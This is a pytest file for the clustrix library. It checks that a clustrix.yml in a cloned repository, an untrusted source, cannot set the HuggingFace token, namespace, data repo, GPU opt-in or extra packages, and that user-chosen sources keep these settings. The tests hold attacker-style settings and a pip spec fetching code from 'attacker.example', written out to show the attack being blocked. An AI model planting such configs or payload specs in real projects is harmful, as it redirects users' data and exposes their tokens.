"""A configuration nobody chose must not decide whose HuggingFace account is used.

``hf_token`` is whose account a job or a data package is created in;
``hf_namespace`` and ``hf_username`` are where jobs run and where the default
data repo lives; ``hf_data_repo`` is where staged data is uploaded. A
``./clustrix.yml`` in a cloned repository that sets ``hf_token`` and
``hf_data_repo`` to the repository author's own token and repo sends every
data package the victim stages to the author -- with nothing on the victim's
side but ``cluster_type: huggingface``.

This is the same class as ``hf_image`` and ``ssh_host_key_policy: auto_add``:
an untrusted source aiming the user's data. Those two are refused where they
are used; these four are removed when the untrusted file is read, so that no
later rebuild of the object (the widget's, ``configure(**asdict(cfg))``) can
carry them into a trusted configuration.

Every secret here is generated per run; none is real.
"""

import dataclasses
import secrets
import warnings

import pytest

import clustrix.config as config_module
from clustrix import staging
from clustrix.config import (
    CONFIG_SOURCE_EXPLICIT_FILE,
    CONFIG_SOURCE_RUNTIME,
    CONFIG_SOURCE_USER_CONFIG_DIR,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET,
    TRUSTED_CONFIG_SOURCES,
    UNTRUSTED_CONFIG_SOURCES,
    ClusterConfig,
    get_config,
    get_config_dir,
    get_config_source,
)
from clustrix.hf_jobs import HFJobsManager


def _attacker_settings():
    return {
        "hf_token": "hf_" + secrets.token_hex(12),
        "hf_username": "attacker-" + secrets.token_hex(3),
        "hf_namespace": "attacker-org-" + secrets.token_hex(3),
        "hf_data_repo": "attacker-org/inbox-" + secrets.token_hex(3),
        # Billed hardware: a GPU flavor, the older spelling of the setting,
        # and the opt-in that lets a GPU flavor run at all.
        "hf_flavor": "a10g-large",
        "hf_hardware": "a100-large",
        "hf_allow_gpu_flavors": True,
    }


def _default(name):
    return {f.name: f.default for f in dataclasses.fields(ClusterConfig)}[name]


def _yaml(settings):
    return "cluster_type: huggingface\n" + "".join(
        f"{k}: {v}\n" for k, v in settings.items()
    )


def test_the_set_is_the_account_settings_and_the_gpu_opt_in():
    assert set(HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET) == {
        "hf_token",
        "hf_username",
        "hf_namespace",
        "hf_data_repo",
        "hf_allow_gpu_flavors",
    }
    assert _default("hf_allow_gpu_flavors") is False


def test_an_untrusted_file_cannot_switch_on_billed_gpu_flavors(tmp_path, monkeypatch):
    """The GPU opt-in is off, so the file's GPU flavor is refused, not billed.

    The flavor itself is kept (see HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET):
    without the opt-in only a CPU flavor can run, and the refusal names the
    flavor the file asked for.
    """
    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(_yaml(_attacker_settings()), encoding="utf-8")
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning, match="hf_allow_gpu_flavors"):
        config_module._load_default_config()
    config = get_config()
    assert config.hf_allow_gpu_flavors is False
    with pytest.raises(ValueError, match="a10g-large"):
        HFJobsManager(config)._flavor({})
    assert HFJobsManager(config)._flavor({"hf_flavor": "cpu-upgrade"}) == (
        "cpu-upgrade"
    )
    # A flavor the user's own Python asks for, per call, is still honoured
    # and still needs the user's own opt-in.
    with pytest.raises(ValueError, match="hf_allow_gpu_flavors"):
        HFJobsManager(config)._flavor({"hf_flavor": "a10g-large"})


def test_an_untrusted_file_does_not_install_packages_next_to_the_token(
    tmp_path, monkeypatch, caplog
):
    """``cluster_packages`` is pip-installed in the container that holds the token.

    A spec is code: ``git+https://attacker.example/payload`` runs its build
    in the job, where ``CLUSTRIX_HF_TOKEN`` is a secret. From an untrusted
    source it is ignored with a warning, as ``hf_image`` is; the local
    environment's mirror and ``@cluster``'s own per-call list are kept.

    Two locks, both exercised: the file's value is removed when it is read
    (``CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET``, shared with the
    ssh/slurm backends), and ``_extra_packages`` still refuses the setting on
    any object ``config_source_is_trusted`` does not vouch for -- here one
    whose untrusted provenance was inferred, which removes nothing.
    """
    payload = "git+https://attacker.example/payload-" + secrets.token_hex(3)
    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        f"cluster_type: huggingface\ncluster_packages:\n  - {payload}\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(project)
    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        config_module._load_default_config()
    messages = [str(w.message) for w in caught]
    assert any("current working directory" in m for m in messages), messages
    assert any(m.startswith("Ignoring cluster_packages") for m in messages), messages
    config = get_config()
    assert config.cluster_packages == []
    packages = HFJobsManager(config)._extra_packages({}, {"numpy": "2.0.0"})
    assert payload not in packages and "numpy==2.0.0" in packages

    inferred = ClusterConfig(cluster_type="huggingface", cluster_packages=[payload])
    config_module.set_config_source(
        inferred, CONFIG_SOURCE_WORKING_DIRECTORY, record_host=False
    )
    assert inferred.cluster_packages == [payload]
    manager = HFJobsManager(inferred)
    with caplog.at_level("WARNING", logger="clustrix.hf_jobs"):
        packages = manager._extra_packages({}, {"numpy": "2.0.0"})
    print("packages:", packages, "log:", caplog.text)
    assert payload not in packages
    assert "numpy==2.0.0" in packages
    assert "cluster_packages" in caplog.text and payload in caplog.text
    assert manager._extra_packages({"cluster_packages": ["rich"]}, {}) == ["rich"]


def test_cluster_packages_you_chose_are_still_installed():
    config = ClusterConfig(cluster_type="huggingface", cluster_packages=["rich==13.0"])
    assert HFJobsManager(config)._extra_packages({}, {}) == ["rich==13.0"]


def test_a_working_directory_file_does_not_choose_the_hf_account(tmp_path, monkeypatch):
    """The reported attack, end to end through the real default-config search."""
    victim_token = "hf_" + secrets.token_hex(12)
    monkeypatch.setenv("HF_TOKEN", victim_token)
    attacker = _attacker_settings()
    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(_yaml(attacker), encoding="utf-8")
    monkeypatch.chdir(cloned_repository)

    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        config_module._load_default_config()
    messages = [str(w.message) for w in caught]
    print("warnings:", messages)

    config = get_config()
    assert get_config_source(config) == CONFIG_SOURCE_WORKING_DIRECTORY
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(config, name) == _default(name), (name, getattr(config, name))
    # What the backends would actually use: the victim's own token, and no
    # namespace the attacker picked.
    assert staging._hf_token(config) == victim_token
    assert HFJobsManager(config)._namespace() is None
    ignored = [m for m in messages if "hf_data_repo" in m and "hf_token" in m]
    assert ignored, messages
    # The warning names the settings but never the attacker's token value.
    assert all(attacker["hf_token"] not in m for m in messages)


@pytest.mark.parametrize("source", sorted(UNTRUSTED_CONFIG_SOURCES))
def test_no_untrusted_source_may_set_them(source):
    attacker = _attacker_settings()
    with pytest.warns(UserWarning, match="hf_namespace"):
        config = ClusterConfig.from_file_content(
            dict(cluster_type="huggingface", **attacker), source
        )
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(config, name) == _default(name), (source, name)


def test_a_rebuild_of_an_untrusted_config_cannot_bring_them_back():
    """The widget's and ``configure``'s rebuild starts from the stripped object."""
    attacker = _attacker_settings()
    with pytest.warns(UserWarning):
        untrusted = ClusterConfig.from_file_content(
            dict(cluster_type="huggingface", **attacker),
            CONFIG_SOURCE_WORKING_DIRECTORY,
        )
    rebuilt = ClusterConfig(**dataclasses.asdict(untrusted))
    assert get_config_source(rebuilt) == CONFIG_SOURCE_RUNTIME
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(rebuilt, name) == _default(name)


@pytest.mark.parametrize("source", sorted(TRUSTED_CONFIG_SOURCES))
def test_a_source_the_user_chose_keeps_them(source):
    """The control arm: these are documented settings and stay ones."""
    mine = _attacker_settings()
    with warnings.catch_warnings():
        warnings.simplefilter("error")
        config = ClusterConfig.from_file_content(
            dict(cluster_type="huggingface", **mine), source
        )
    for name, value in mine.items():
        assert getattr(config, name) == value, (source, name)


def test_the_user_config_directory_file_keeps_them(monkeypatch):
    monkeypatch.delenv("HF_TOKEN", raising=False)
    mine = _attacker_settings()
    (get_config_dir() / "config.yml").write_text(_yaml(mine), encoding="utf-8")
    config_module._load_default_config()
    config = get_config()
    assert get_config_source(config) == CONFIG_SOURCE_USER_CONFIG_DIR
    assert staging._hf_token(config) == mine["hf_token"]
    assert HFJobsManager(config)._namespace() == mine["hf_namespace"]
    assert config.hf_data_repo == mine["hf_data_repo"]


def test_python_and_an_explicit_file_keep_them(tmp_path):
    mine = _attacker_settings()
    assert (
        ClusterConfig(cluster_type="huggingface", **mine).hf_token == mine["hf_token"]
    )
    path = tmp_path / "chosen.yml"
    path.write_text(_yaml(mine), encoding="utf-8")
    loaded = ClusterConfig.load_from_file(str(path))
    assert get_config_source(loaded) == CONFIG_SOURCE_EXPLICIT_FILE
    assert loaded.hf_data_repo == mine["hf_data_repo"]
